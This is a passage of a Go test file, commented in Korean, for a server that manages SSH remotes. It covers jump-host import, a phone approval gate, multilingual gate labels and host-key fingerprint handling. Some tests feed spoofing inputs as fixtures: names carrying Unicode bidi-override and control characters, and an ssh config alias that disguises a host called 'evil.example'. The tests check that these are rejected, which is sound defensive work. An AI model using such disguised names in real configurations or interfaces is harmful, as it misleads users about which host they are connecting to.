	for _, want := range []string{`"alias":"inner","result":"added"`, `"alias":"bastion","result":"added"`, `"alias":"multi","result":"jump-complex"`, `"alias":"userhost","result":"jump-complex"`, `"alias":"unk","result":"jump-unregistered"`, `"alias":"nojump","result":"added"`} {
		if !strings.Contains(body, want) {
			t.Fatalf("가져오기 결과에 %s 없음: %s", want, body)
		}
	}
	var bastionID string
	for _, e := range s.remotes.list {
		if e.Name == "bastion" {
			bastionID = e.ID
		}
	}
	for _, e := range s.remotes.list {
		if e.Name == "inner" && (e.Jump != bastionID || e.Host != "10.0.0.5") {
			t.Fatalf("inner 점프 %+v", e)
		}
		if e.Name == "nojump" && e.Jump != "" {
			t.Fatal("ProxyJump none에 점프가 붙음")
		}
	}
	if w := remotesDo(h, s, "mac", "GET", "/api/remotes/sshconfig", ""); !strings.Contains(w.Body.String(), `"jump":"bastion"`) {
		t.Fatalf("가져온 뒤 점프 표시 %s", w.Body)
	}
	// bastion이 inner의 점프인데 config에서 bastion에 점프를 달면 깊이 2라 거절
	_ = os.WriteFile(cfg, []byte(strings.Replace(sshCfgJump, "  User jb\n", "  User jb\n  ProxyJump nojump\n", 1)), 0o600)
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes/import", `{"hosts":["bastion"]}`); !strings.Contains(w.Body.String(), `"result":"jump-depth"`) {
		t.Fatalf("깊이 2 가져오기 %s", w.Body)
	}
}

// 휴대폰 관문 문구가 길면 관문을 부르기 전에 409 gate-label-too-long(하나·그룹 모두), Mac은 그대로 열림.
func TestRemotesGateLabelTooLong(t *testing.T) {
	s, h, _ := remotesTestServer(t)
	gid := groupAdd(t, h, s, `{"name":"G"}`)
	long := strings.Repeat("x", 700)
	id := remotesAdd(t, h, s, `{"name":"n","host":"h","user":"u","cmd":"`+long+`","group":"`+gid+`"}`).ID
	_ = s.remotes.setHostKey(id, "SHA256:x")
	called := 0
	remoteGatePassFn = func(*Server, *http.Request, string, []byte) error { called++; return nil }
	remoteOpenFn = func(*Server, *http.Request, RemoteTarget) (string, error) { return "R-1", nil }
	for _, p := range []string{"/api/remotes/" + id + "/open", "/api/remote-groups/" + gid + "/open"} {
		if w := remotesDo(h, s, "device:p", "POST", p, ""); w.Code != 409 || !strings.Contains(w.Body.String(), "gate-label-too-long") {
			t.Fatalf("%s %d %s", p, w.Code, w.Body)
		}
	}
	if called != 0 {
		t.Fatal("긴 문구인데 관문을 부름")
	}
	if _, _, err := s.remoteActionText(id); err == nil || err.Error() != "gate-label-too-long" {
		t.Fatalf("③ 문구 %v", err)
	}
	if _, _, err := s.remoteGroupActionText(gid); err == nil || err.Error() != "gate-label-too-long" {
		t.Fatalf("③ 그룹 문구 %v", err)
	}
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes/"+id+"/open", ""); w.Code != 200 {
		t.Fatalf("Mac 열기 %d", w.Code)
	}
}

// ① 모양 검사(sshCheckTarget)에 걸리는 항목: 하나 열기는 관문보다 먼저 400, 그룹은 그 구성원만 계획에서 뺀다.
func TestRemotesSSHCheckTarget(t *testing.T) {
	s, h, _ := remotesTestServer(t)
	key, _ := s.remotes.signKey()
	gid := groupAdd(t, h, s, `{"name":"G","agent":"claude"}`)
	good := remotesAdd(t, h, s, `{"name":"good","host":"g","user":"u","group":"`+gid+`"}`).ID
	bad := remotesAdd(t, h, s, `{"name":"bad","host":"b","user":"u","group":"`+gid+`"}`).ID
	for _, id := range []string{good, bad} {
		_ = s.remotes.setHostKey(id, "SHA256:x")
	}
	// 서명은 맞지만 ①이 받지 않는 모양(②가 다른 길로 놓친 경우를 흉내)
	e := s.remotes.find(bad)
	e.User = ""
	e.Mac = remoteSig(key, e)
	called := 0
	remoteGatePassFn = func(*Server, *http.Request, string, []byte) error { called++; return nil }
	var opened []string
	remoteOpenFn = func(_ *Server, _ *http.Request, tg RemoteTarget) (string, error) {
		opened = append(opened, tg.Name)
		return "R-" + tg.Name, nil
	}
	for _, a := range []string{"mac", "device:p"} {
		if w := remotesDo(h, s, a, "POST", "/api/remotes/"+bad+"/open", ""); w.Code != 400 || !strings.Contains(w.Body.String(), "remote-target") {
			t.Fatalf("%s 하나 열기 %d %s", a, w.Code, w.Body)
		}
	}
	if called != 0 || len(opened) != 0 {
		t.Fatalf("모양 오류인데 관문 %d번·열기 %v", called, opened)
	}
	txt, _, err := s.remoteGroupActionText(gid + "/lang=ko")
	if err != nil || strings.Contains(txt, "bad ") || !strings.Contains(txt, "그룹 G 1곳: good") || !strings.Contains(txt, "빠짐 1곳") {
		t.Fatalf("그룹 문구 %q %v", txt, err)
	}
	for _, a := range []string{"mac", "device:p"} {
		opened = nil
		w := remotesDo(h, s, a, "POST", "/api/remote-groups/"+gid+"/open", "")
		if w.Code != 200 || len(opened) != 1 || opened[0] != "good" || !strings.Contains(w.Body.String(), `"name":"bad","result":"invalid-target"`) {
			t.Fatalf("%s 그룹 열기 %d %s %v", a, w.Code, w.Body, opened)
		}
	}
}

// 이름(원격지·그룹)의 양방향·제어 문자: 등록·고치기·그룹·가져오기 모두 400 name-bad-char(가져오기는 후보에서 뺌).
// 이미 저장된 이름은 목록·열기·다시 확인에서는 그대로 두고, 고칠 때만 막는다(기획 검토·검토).
func TestRemotesNameBadChar(t *testing.T) {
	s, h, dir := remotesTestServer(t)
	id := remotesAdd(t, h, s, airBody).ID
	gid := groupAdd(t, h, s, `{"name":"G"}`)
	chars := []string{"‪", "‫", "‬", "‭", "‮", "⁦", "⁧", "⁨", "⁩", "‎", "‏", "؜", "\n", "\t"}
	for _, c := range chars {
		name := "pr" + c + "od"
		nb, _ := json.Marshal(map[string]any{"name": name, "host": "h", "user": "u"})
		pb, _ := json.Marshal(map[string]any{"name": name})
		for _, x := range []struct{ m, p, b string }{
			{"POST", "/api/remotes", string(nb)},
			{"PATCH", "/api/remotes/" + id, string(pb)},
			{"POST", "/api/remote-groups", string(pb)},
			{"PATCH", "/api/remote-groups/" + gid, string(pb)},
		} {
			w := remotesDo(h, s, "mac", x.m, x.p, x.b)
			if w.Code != 400 || !strings.Contains(w.Body.String(), `"code":"name-bad-char"`) {
				t.Fatalf("%s %s 이름 %q: %d %s", x.m, x.p, name, w.Code, w.Body)
			}
		}
	}
	// 길이 오류는 그대로 remote-name
	if w := remotesDo(h, s, "mac", "PATCH", "/api/remotes/"+id, `{"name":""}`); w.Code != 400 || !strings.Contains(w.Body.String(), `"code":"remote-name"`) {
		t.Fatalf("빈 이름 %d %s", w.Code, w.Body)
	}
	// 가져오기: 별칭에 문자가 있으면 후보에서 빠지고, 골라도 missing
	cfg := filepath.Join(dir, "config")
	_ = os.WriteFile(cfg, []byte("Host pr‮od\n  HostName evil.example\nHost ok\n  HostName ok.example\n"), 0o600)
	sshConfigPathFn = func() (string, error) { return cfg, nil }
	if w := remotesDo(h, s, "mac", "GET", "/api/remotes/sshconfig", ""); strings.Contains(w.Body.String(), "evil.example") || !strings.Contains(w.Body.String(), "ok.example") {
		t.Fatalf("가져오기 후보 %s", w.Body)
	}
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes/import", `{"hosts":["pr‮od"]}`); !strings.Contains(w.Body.String(), `"result":"missing"`) {
		t.Fatalf("가져오기 %s", w.Body)
	}
	// 이미 저장된 이름(예전 판에서 들어온 경우): 이름은 서명 밖이라 그대로 열리고, 다시 확인도 된다. 고칠 때만 막힌다.
	s.remotes.find(id).Name = "pr‮od"
	s.remotes.findGroup(gid).Name = "G⁧"
	if l := remotesListOf(t, h, s, "mac"); l[0]["verified"] != true {
		t.Fatalf("저장된 이름 목록 %v", l[0])
	}
	remoteOpenFn = func(*Server, *http.Request, RemoteTarget) (string, error) { return "R-1", nil }
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes/"+id+"/open", ""); w.Code != 200 {
		t.Fatalf("저장된 이름 열기 %d", w.Code)
	}
	s.remotes.find(id).Cmd = "changed"
	conf := `{"host":"air.local","port":22,"user":"qa","dir":"~/dev/x","cmd":"changed","agent":"claude","auth":"railpunch","jump":"","group":""}`
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes/"+id+"/confirm", conf); w.Code != 200 {
		t.Fatalf("저장된 이름 다시 확인 %d %s", w.Code, w.Body)
	}
	s.remotes.findGroup(gid).Cmd = "changed"
	if w := remotesDo(h, s, "mac", "POST", "/api/remote-groups/"+gid+"/confirm", `{"dir":"","cmd":"changed","agent":""}`); w.Code != 200 {
		t.Fatalf("저장된 그룹 이름 다시 확인 %d %s", w.Code, w.Body)
	}
	if w := remotesDo(h, s, "mac", "PATCH", "/api/remotes/"+id, `{"color":"teal"}`); w.Code != 400 || !strings.Contains(w.Body.String(), "name-bad-char") {
		t.Fatalf("이름은 그대로 두고 다른 칸 고치기 %d %s", w.Code, w.Body)
	}
	if w := remotesDo(h, s, "mac", "PATCH", "/api/remotes/"+id, `{"name":"prod","color":"teal"}`); w.Code != 200 {
		t.Fatalf("이름 고치기 %d %s", w.Code, w.Body)
	}
	if w := remotesDo(h, s, "mac", "PATCH", "/api/remote-groups/"+gid, `{"name":"G2"}`); w.Code != 200 {
		t.Fatalf("그룹 이름 고치기 %d %s", w.Code, w.Body)
	}
}

// 저장된 나쁜 이름(목록 파일만 고쳐도 생김): 휴대폰 열기는 관문 전에 409 name-bad-char, Mac은 그대로(⑥ nit).
func TestRemotesNameBadCharPhone(t *testing.T) {
	s, h, _ := remotesTestServer(t)
	jump := remotesAdd(t, h, s, `{"name":"j","host":"j","user":"u"}`).ID
	gid := groupAdd(t, h, s, `{"name":"G"}`)
	a := remotesAdd(t, h, s, `{"name":"a","host":"a","user":"u","group":"`+gid+`"}`).ID
	b := remotesAdd(t, h, s, `{"name":"b","host":"b","user":"u","jump":"`+jump+`","group":"`+gid+`"}`).ID
	for _, id := range []string{jump, a, b} {
		_ = s.remotes.setHostKey(id, "SHA256:x")
	}
	called := 0
	remoteGatePassFn = func(*Server, *http.Request, string, []byte) error { called++; return nil }
	remoteOpenFn = func(*Server, *http.Request, RemoteTarget) (string, error) { return "R-1", nil }
	check := func(label string, bad func(), fix func()) {
		t.Helper()
		bad()
		for _, p := range []string{"/api/remotes/" + b + "/open", "/api/remote-groups/" + gid + "/open"} {
			if w := remotesDo(h, s, "device:p", "POST", p, ""); w.Code != 409 || !strings.Contains(w.Body.String(), `"code":"name-bad-char"`) || !strings.Contains(w.Body.String(), "Mac 화면") {
				t.Fatalf("%s %s %d %s", label, p, w.Code, w.Body)
			}
		}
		if _, _, err := s.remoteActionText(b); err == nil || err.Error() != "name-bad-char" {
			t.Fatalf("%s ③ 문구 %v", label, err)
		}
		if _, _, err := s.remoteGroupActionText(gid); err == nil || err.Error() != "name-bad-char" {
			t.Fatalf("%s ③ 그룹 문구 %v", label, err)
		}
		if w := remotesDo(h, s, "mac", "POST", "/api/remotes/"+b+"/open", ""); w.Code != 200 {
			t.Fatalf("%s Mac 열기 %d", label, w.Code)
		}
		fix()
	}
	check("대상 이름", func() { s.remotes.find(b).Name = "b‮" }, func() { s.remotes.find(b).Name = "b" })
	check("점프 이름", func() { s.remotes.find(jump).Name = "j⁦" }, func() { s.remotes.find(jump).Name = "j" })
	check("그룹 이름", func() {
		s.remotes.findGroup(gid).Name = "G\n"
		s.remotes.find(b).Name = "b‏" // 하나 열기 쪽도 걸리게
	}, func() { s.remotes.findGroup(gid).Name = "G"; s.remotes.find(b).Name = "b" })
	if called != 0 {
		t.Fatalf("나쁜 이름인데 관문을 %d번 부름", called)
	}
	if w := remotesDo(h, s, "device:p", "POST", "/api/remotes/"+b+"/open", ""); w.Code != 200 || called != 1 {
		t.Fatalf("고친 뒤 휴대폰 열기 %d", w.Code)
	}
}

// 휴대폰 관문 문구 언어(remotes_lang.go): 7개 언어 문장, 언어는 action에 묶임, 모르는 lang은 en, ref lang은 엄격.
func TestRemotesGateLang(t *testing.T) {
	s, h, _ := remotesTestServer(t)
	jb := remotesAdd(t, h, s, `{"name":"b","host":"b.example","user":"jb","port":2222}`).ID
	gid := groupAdd(t, h, s, `{"name":"G","agent":"claude"}`)
	id := remotesAdd(t, h, s, `{"name":"n","host":"10.0.0.5","user":"qa","dir":"~/app","jump":"`+jb+`","group":"`+gid+`"}`).ID
	sh := remotesAdd(t, h, s, `{"name":"s","host":"h","user":"u","agent":"shell","group":"`+gid+`"}`).ID
	for _, x := range []string{jb, id, sh} {
		_ = s.remotes.setHostKey(x, "SHA256:x")
	}
	want := map[string]string{
		"ko":      "n qa@10.0.0.5:22 (경유 b jb@b.example:2222)에 접속하면 실행: claude (폴더 ~/app)",
		"en":      "Connect to n qa@10.0.0.5:22 (via b jb@b.example:2222) and run: claude (folder ~/app)",
		"es":      "Conectar a n qa@10.0.0.5:22 (vía b jb@b.example:2222) y ejecutar: claude (carpeta ~/app)",
		"fr":      "Connexion à n qa@10.0.0.5:22 (via b jb@b.example:2222), puis exécution : claude (dossier ~/app)",
		"ja":      "n qa@10.0.0.5:22 (b jb@b.example:2222 経由) に接続して実行: claude (フォルダ ~/app)",
		"zh-Hans": "连接 n qa@10.0.0.5:22（经由 b jb@b.example:2222）后运行：claude（文件夹 ~/app）",
		"zh-Hant": "連線至 n qa@10.0.0.5:22（經由 b jb@b.example:2222）後執行：claude（資料夾 ~/app）",
	}
	acts := map[string]string{}
	gacts := map[string]string{}
	for _, l := range gateLangs {
		txt, act, err := s.remoteActionText(id + "/lang=" + l)
		if err != nil || txt != want[l] {
			t.Fatalf("%s 문구 %q %v", l, txt, err)
		}
		acts[string(act)] = l
		gtxt, gact, err := s.remoteGroupActionText(gid + "/lang=" + l)
		if err != nil || !strings.Contains(gtxt, gatePh(l).Shell) || !strings.Contains(gtxt, gatePh(l).GSep) {
			t.Fatalf("%s 그룹 문구 %q %v", l, gtxt, err)
		}
		gacts[string(gact)] = l
		if l != "ko" && strings.ContainsAny(gtxt, "경유실행폴더그룹곳") {
			t.Fatalf("%s 그룹 문구에 한국어 %q", l, gtxt)
		}
	}
	if len(acts) != 7 || len(gacts) != 7 {
		t.Fatalf("언어마다 action이 달라야 함 %d %d", len(acts), len(gacts))
	}
	if g, _, _ := s.remoteGroupActionText(gid + "/lang=zh-Hans"); !strings.HasPrefix(g, "群组 G，2 个远程主机：") || !strings.Contains(g, "；s u@h:22 运行 登录 Shell") {
		t.Fatalf("zh 그룹 문구 %q", g)
	}
	// zh: 전각 「）」 뒤는 붙이고, 아니면 빈칸
	if g, _, _ := s.remoteGroupActionText(gid + "/lang=zh-Hant"); !strings.Contains(g, "（經由 b jb@b.example:2222）執行 claude（資料夾 ~/app）；s u@h:22 執行 登入 Shell") {
		t.Fatalf("zh-Hant 그룹 빈칸 %q", g)
	}
	// lang 없는 옛 ref = en(문구·action 같음)
	t0, a0, _ := s.remoteActionText(id)
	t1, a1, _ := s.remoteActionText(id + "/lang=en")
	if t0 != t1 || string(a0) != string(a1) {
		t.Fatal("lang 없는 ref가 en과 다름")
	}
	// ref lang은 엄격(서버가 만든 값)
	for _, bad := range []string{"/lang=de", "/lang=EN", "/lang=", "/lang=zh", "/lang=en/agent=codex", "/lang=en/lang=ko", "/lang=ko "} {
		if _, _, err := s.remoteActionText(id + bad); err == nil {
			t.Fatalf("ref %q 받아들임", bad)
		}
		if _, _, err := s.remoteGroupActionText(gid + bad); err == nil {
			t.Fatalf("그룹 ref %q 받아들임", bad)
		}
	}
	// 열기: 본문 lang → ref, 모르는 값은 en. 받은 ref로 만든 action으로만 통과
	var passed []byte
	remoteGateIsOff = func(error) bool { return false }
	remoteGatePassFn = func(_ *Server, _ *http.Request, _ string, a []byte) error {
		if passed != nil && string(a) == string(passed) {
			return nil
		}
		return errors.New("need")
	}
	opened := 0
	remoteOpenFn = func(*Server, *http.Request, RemoteTarget) (string, error) { opened++; return "R-1", nil }
	for body, l := range map[string]string{`{"lang":"fr"}`: "fr", `{"lang":"zh-Hant"}`: "zh-Hant", `{"lang":"de"}`: "en", `{"lang":"KO"}`: "en", `{"lang":""}`: "en", ``: "en"} {
		w := remotesDo(h, s, "device:p", "POST", "/api/remotes/"+id+"/open", body)
		if w.Code != 403 || !strings.Contains(w.Body.String(), `"ref":"`+id+`/lang=`+l+`"`) {
			t.Fatalf("본문 %s → %d %s", body, w.Code, w.Body)
		}
		w = remotesDo(h, s, "device:p", "POST", "/api/remote-groups/"+gid+"/open", body)
		if w.Code != 403 || !strings.Contains(w.Body.String(), `"ref":"`+gid+`/lang=`+l+`"`) {
			t.Fatalf("그룹 본문 %s → %d %s", body, w.Code, w.Body)
		}
	}
	if w := remotesDo(h, s, "device:p", "POST", "/api/remotes/"+id+"/open", `{"agent":"codex","lang":"ja"}`); !strings.Contains(w.Body.String(), `"ref":"`+id+`/agent=codex/lang=ja"`) {
		t.Fatalf("agent+lang ref %s", w.Body)
	}
	_, passed, _ = s.remoteActionText(id + "/lang=fr") // fr 화면에서 통과
	if w := remotesDo(h, s, "device:p", "POST", "/api/remotes/"+id+"/open", `{"lang":"ko"}`); w.Code != 403 || opened != 0 {
		t.Fatalf("fr 통과로 ko 열기 %d", w.Code)
	}
	if w := remotesDo(h, s, "device:p", "POST", "/api/remotes/"+id+"/open", `{"lang":"fr"}`); w.Code != 200 || opened != 1 {
		t.Fatalf("fr 통과로 fr 열기 %d", w.Code)
	}
	_, passed, _ = s.remoteGroupActionText(gid + "/lang=es")
	if w := remotesDo(h, s, "device:p", "POST", "/api/remote-groups/"+gid+"/open", `{"lang":"en"}`); w.Code != 403 || opened != 1 {
		t.Fatalf("es 통과로 en 그룹 열기 %d", w.Code)
	}
	if w := remotesDo(h, s, "device:p", "POST", "/api/remote-groups/"+gid+"/open", `{"lang":"es"}`); w.Code != 200 || opened != 3 {
		t.Fatalf("es 통과로 es 그룹 열기 %d %d", w.Code, opened)
	}
	// ref 가장 긴 꼴도 ③ 한도(128바이트) 안
	for _, a := range []string{"", "claude", "codex", "shell"} {
		for _, l := range gateLangs {
			if r := remoteRef(strings.Repeat("f", 16), a, l); len(r) > 128 || !remoteRefRe.MatchString(r) {
				t.Fatalf("ref %q %d바이트", r, len(r))
			}
		}
	}
	if r := remoteRef("ffffffffffffffff", "codex", "zh-Hans"); len(r) != 41 {
		t.Fatalf("가장 긴 ref %q", r)
	}
}

// 590자 한도는 고른 언어의 문장에 걸린다: 같은 원격지·그룹이 ko는 통과(관문으로), fr은 409.
func TestRemotesGateLangLength(t *testing.T) {
	s, h, _ := remotesTestServer(t)
	gid := groupAdd(t, h, s, `{"name":"G"}`)
	id := remotesAdd(t, h, s, `{"name":"n","host":"h","user":"u","cmd":"a"}`).ID
	gm := remotesAdd(t, h, s, `{"name":"m","host":"h2","user":"u","cmd":"a","group":"`+gid+`"}`).ID
	for _, x := range []string{id, gm} {
		_ = s.remotes.setHostKey(x, "SHA256:x")
	}
	fill := func(rid string, text func(string) string) {
		t.Helper()
		lk, lf := utf8.RuneCountInString(text("ko")), utf8.RuneCountInString(text("fr"))
		if lf <= lk {
			t.Fatalf("fr이 ko보다 짧음 %d %d", lk, lf)
		}
		cmd := strings.Repeat("a", 1+gateLabelMax-lk) // ko 문장이 정확히 590자
		remotesPatch(t, h, s, rid, `{"cmd":"`+cmd+`"}`, 200)
		_ = s.remotes.setHostKey(rid, "SHA256:x")
	}
	fill(id, func(l string) string { x, _, _ := s.remoteActionText(id + "/lang=" + l); return x })
	fill(gm, func(l string) string { x, _, _ := s.remoteGroupActionText(gid + "/lang=" + l); return x })
	if x, _, err := s.remoteActionText(id + "/lang=ko"); err != nil || utf8.RuneCountInString(x) != gateLabelMax {
		t.Fatalf("ko 하나 %d %v", utf8.RuneCountInString(x), err)
	}
	if x, _, err := s.remoteGroupActionText(gid + "/lang=ko"); err != nil || utf8.RuneCountInString(x) != gateLabelMax {
		t.Fatalf("ko 그룹 %d %v", utf8.RuneCountInString(x), err)
	}
	remoteGateIsOff = func(error) bool { return false }
	remoteOpenFn = func(*Server, *http.Request, RemoteTarget) (string, error) { return "R-1", nil }
	remoteGatePassFn = func(*Server, *http.Request, string, []byte) error { return errors.New("need") }
	for _, p := range []string{"/api/remotes/" + id + "/open", "/api/remote-groups/" + gid + "/open"} {
		if w := remotesDo(h, s, "device:p", "POST", p, `{"lang":"ko"}`); w.Code != 403 || !strings.Contains(w.Body.String(), "gate-required") {
			t.Fatalf("ko %s %d %s", p, w.Code, w.Body)
		}
		if w := remotesDo(h, s, "device:p", "POST", p, `{"lang":"fr"}`); w.Code != 409 || !strings.Contains(w.Body.String(), `"code":"gate-label-too-long"`) {
			t.Fatalf("fr %s %d %s", p, w.Code, w.Body)
		}
	}
	if _, _, err := s.remoteActionText(id + "/lang=fr"); err == nil || err.Error() != "gate-label-too-long" {
		t.Fatalf("③ fr 문구 %v", err)
	}
	if _, _, err := s.remoteGroupActionText(gid + "/lang=fr"); err == nil || err.Error() != "gate-label-too-long" {
		t.Fatalf("③ fr 그룹 문구 %v", err)
	}
}

// 종이 색 tint(1.3.0, 검토 DESIGN ③): 프로젝트와 같은 다섯 열쇠 + 없음, 노선 color와 따로, 서명 밖, Mac 화면만 바꿈.
func TestRemotesTint(t *testing.T) {
	s, h, _ := remotesTestServer(t)
	id := remotesAdd(t, h, s, `{"name":"a","host":"h","user":"u","color":"teal","tint":"mint"}`).ID
	plain := remotesAdd(t, h, s, `{"name":"b","host":"h2","user":"u"}`).ID
	tintOf := func(rid string) (any, bool) {
		for _, x := range remotesListOf(t, h, s, "mac") {
			if x["id"] == rid {
				v, ok := x["tint"]
				return v, ok
			}
		}
		t.Fatalf("목록에 %s 없음", rid)
		return nil, false
	}
	if v, _ := tintOf(id); v != "mint" {
		t.Fatalf("만들 때 tint %v", v)
	}
	if _, ok := tintOf(plain); ok {
		t.Fatal("없음인데 tint 칸이 나옴")
	}
	for _, k := range tintKeys {
		remotesPatch(t, h, s, id, `{"tint":"`+k+`"}`, 200)
		if v, _ := tintOf(id); v != k {
			t.Fatalf("tint %s → %v", k, v)
		}
	}
	for _, bad := range []string{"red", "Yellow", " yellow", "teal", "yellow\n", "‮mint"} {
		b, _ := json.Marshal(map[string]string{"tint": bad})
		if w := remotesDo(h, s, "mac", "PATCH", "/api/remotes/"+id, string(b)); w.Code != 400 || !strings.Contains(w.Body.String(), `"code":"remote-tint"`) {
			t.Fatalf("tint %q → %d %s", bad, w.Code, w.Body)
		}
		bb, _ := json.Marshal(map[string]string{"name": "x", "host": "h9", "user": "u", "tint": bad})
		if w := remotesDo(h, s, "mac", "POST", "/api/remotes", string(bb)); w.Code != 400 || !strings.Contains(w.Body.String(), `"code":"remote-tint"`) {
			t.Fatalf("만들기 tint %q → %d %s", bad, w.Code, w.Body)
		}
	}
	// 노선 색과 따로, 서명 밖(바꿔도 확인됨 그대로), 빈 값 = 없음
	remotesPatch(t, h, s, id, `{"tint":""}`, 200)
	if _, ok := tintOf(id); ok {
		t.Fatal("빈 값으로 지웠는데 tint가 남음")
	}
	e, code := s.verifiedRemote(id)
	if code != "" || e.Color != "teal" {
		t.Fatalf("tint를 바꾸니 확인·노선 색이 바뀜 %q %+v", code, e)
	}
	// Mac 화면 밖은 바꿀 수 없음
	for _, a := range []string{"device:p", "hook"} {
		if w := remotesDo(h, s, a, "PATCH", "/api/remotes/"+id, `{"tint":"sky"}`); w.Code != 403 && w.Code != 401 {
			t.Fatalf("%s tint 바꾸기 %d", a, w.Code)
		}
	}
	// 옛 기록(칸 없음)은 파일에서 읽어도 없음, 확인됨 그대로
	s.remotes.find(plain).Tint = ""
	if _, code := s.verifiedRemote(plain); code != "" {
		t.Fatal("옛 기록이 확인 안 됨")
	}
}

// 실기 후보 5(호스트 키 다시 승인): 사용자·종이 색(tint)·태그만 바꾸면 지문 그대로, 주소(host)를 바꾸면 다시 승인.
// 호스트 키는 주소(host:port·경유)에 묶이고 사용자와는 상관없다. 고치기는 다시 서명하므로 verified는 풀리지 않는다.
func TestRemotesEditUserTintKeepsHostKey(t *testing.T) {
	s, h, _ := remotesTestServer(t)
	id := remotesAdd(t, h, s, airBody).ID
	var forgot []string
	remoteForgetHostKeyFn = func(host string, port int, via string) error {
		forgot = append(forgot, host)
		return nil
	}
	if err := s.remotes.setHostKey(id, "SHA256:abc"); err != nil {
		t.Fatal(err)
	}
	for _, body := range []string{`{"user":"other"}`, `{"tint":"mint"}`, `{"tags":["회사"],"color":"olive"}`} {
		w := remotesDo(h, s, "mac", "PATCH", "/api/remotes/"+id, body)
		if w.Code != 200 || strings.Contains(w.Body.String(), `"hostKeyReapprove":true`) || !strings.Contains(w.Body.String(), "SHA256:abc") {
			t.Fatalf("%s 고치기 %d %s", body, w.Code, w.Body)
		}
	}
	if l := remotesListOf(t, h, s, "mac"); l[0]["verified"] != true || l[0]["needsHostKey"] == true || l[0]["hostKeyFP"] != "SHA256:abc" || l[0]["user"] != "other" || l[0]["tint"] != "mint" || len(forgot) != 0 {
		t.Fatalf("지문 유지 %v %v", l, forgot)
	}
	w := remotesDo(h, s, "mac", "PATCH", "/api/remotes/"+id, `{"host":"air2.local"}`)
	if w.Code != 200 || !strings.Contains(w.Body.String(), `"hostKeyReapprove":true`) || strings.Contains(w.Body.String(), "SHA256:abc") || len(forgot) != 1 || forgot[0] != "air.local" {
		t.Fatalf("주소 고치기 %d %s %v", w.Code, w.Body, forgot)
	}
	if l := remotesListOf(t, h, s, "mac"); l[0]["verified"] != true || l[0]["needsHostKey"] != true || l[0]["hostKeyFP"] != nil {
		t.Fatalf("주소 고친 뒤 %v", l)
	}
	remoteGatePassFn = func(*Server, *http.Request, string, []byte) error { return nil }
	if w := remotesDo(h, s, "device:phone1", "POST", "/api/remotes/"+id+"/open", ""); w.Code != 409 || !strings.Contains(w.Body.String(), "hostkey-unapproved") {
		t.Fatalf("주소 고친 뒤 휴대폰 %d %s", w.Code, w.Body)
	}
}

// 실기 후보 5: 「복제」(웹은 같은 값으로 새 등록 POST)는 원본 항목의 지문(HostKeyFP)을 옮기지 않는다.
// 이 시험의 전용 known_hosts에는 그 주소 줄이 없으므로(= 처음 보는 주소) 새 항목은 needsHostKey로 시작하고 휴대폰은 막힌다.
// known_hosts에 승인된 줄이 있는 주소면 등록 때 지문을 채운다(검토 결정 (b), 검토 고침·시험)

func TestRemotesCopyNeedsHostKey(t *testing.T) {
	s, h, _ := remotesTestServer(t)
	id := remotesAdd(t, h, s, airBody).ID
	if err := s.remotes.setHostKey(id, "SHA256:abc"); err != nil {
		t.Fatal(err)
	}
	copyBody := strings.Replace(airBody, `"name":"Air"`, `"name":"Air 사본","tint":"sky"`, 1)
	c := remotesAdd(t, h, s, copyBody)
	if c.ID == id || !c.Verified || !c.NeedsHostKey {
		t.Fatalf("복제 %+v", c)
	}
	byID := map[string]map[string]any{}
	for _, r := range remotesListOf(t, h, s, "mac") {
		byID[r["id"].(string)] = r
	}
	if byID[c.ID]["hostKeyFP"] != nil || byID[c.ID]["needsHostKey"] != true || byID[c.ID]["tint"] != "sky" || byID[id]["hostKeyFP"] != "SHA256:abc" {
		t.Fatalf("복제 뒤 목록 %v", byID)
	}
	remoteGatePassFn = func(*Server, *http.Request, string, []byte) error { return nil }
	if w := remotesDo(h, s, "device:phone1", "POST", "/api/remotes/"+c.ID+"/open", ""); w.Code != 409 || !strings.Contains(w.Body.String(), "hostkey-unapproved") {
		t.Fatalf("복제본 휴대폰 %d %s", w.Code, w.Body)
	}
	// 지문을 받은 항목만 승인으로 친다: 복제본에 지문을 넣으면 그때부터 통과(①의 승인 뒤 setHostKey와 같은 길)
	if err := s.remotes.setHostKey(c.ID, "SHA256:abc"); err != nil {
		t.Fatal(err)
	}
	if w := remotesDo(h, s, "device:phone1", "POST", "/api/remotes/"+c.ID+"/open", ""); strings.Contains(w.Body.String(), "hostkey-unapproved") {
		t.Fatalf("지문 넣은 뒤 휴대폰 %d %s", w.Code, w.Body)
	}
}

// 서버 키 이어받기(remotes_hostkey.go): 같은 열쇠(주소·포트·점프)의 서명 맞고 승인된 다른 원격지 지문 = known_hosts 승인 줄일 때만.
// 같은 줄을 다른 원격지가 쓰면 고치기·지우기·다시 확인·가져오기가 그 줄을 지우지 않는다.
func TestRemotesHostKeyInherit(t *testing.T) {
	s, h, dir := remotesTestServer(t)
	known := map[string]string{} // 가짜 known_hosts: khAddrVia → 지문
	remoteKnownFPFn = func(host string, port int, via string) (string, bool) {
		fp, ok := known[khAddrVia(host, port, via)]
		return fp, ok
	}
	var forgot []string
	remoteForgetHostKeyFn = func(host string, port int, via string) error {
		k := khAddrVia(host, port, via)
		forgot = append(forgot, k)
		delete(known, k)
		return nil
	}
	fpOf := func(id string) (string, bool) {
		t.Helper()
		e, code := s.verifiedRemote(id)
		if code != "" {
			t.Fatalf("%s 서명 %q", id, code)
		}
		return e.HostKeyFP, !e.NeedsHostKey
	}
	approve := func(id, fp string) { // ① 승인과 같은 결과: known_hosts 줄 + 원격지 지문
		t.Helper()
		e := s.remotes.find(id)
		known[khAddrVia(e.Host, e.Port, e.Jump)] = fp
		if err := s.remotes.setHostKey(id, fp); err != nil {
			t.Fatal(err)
		}
	}
	a := remotesAdd(t, h, s, `{"name":"a","host":"h","user":"u"}`).ID
	approve(a, "SHA256:A")
	// 1) 같은 주소로 새로 만들기(복제): 이어받고, 응답에도 보인다. 휴대폰은 관문까지 간다
	w := remotesDo(h, s, "mac", "POST", "/api/remotes", `{"name":"b","host":"h","user":"other","agent":"codex"}`)
	var bv map[string]any
	_ = json.Unmarshal(w.Body.Bytes(), &bv)
	b, _ := bv["id"].(string)
	if fp, ok := fpOf(b); fp != "SHA256:A" || !ok || bv["hostKeyFP"] != "SHA256:A" || bv["needsHostKey"] != nil {
		t.Fatalf("복제 이어받기 %q %v %v", fp, ok, bv)
	}
	remoteOpenFn = func(*Server, *http.Request, RemoteTarget) (string, error) { return "R-1", nil }
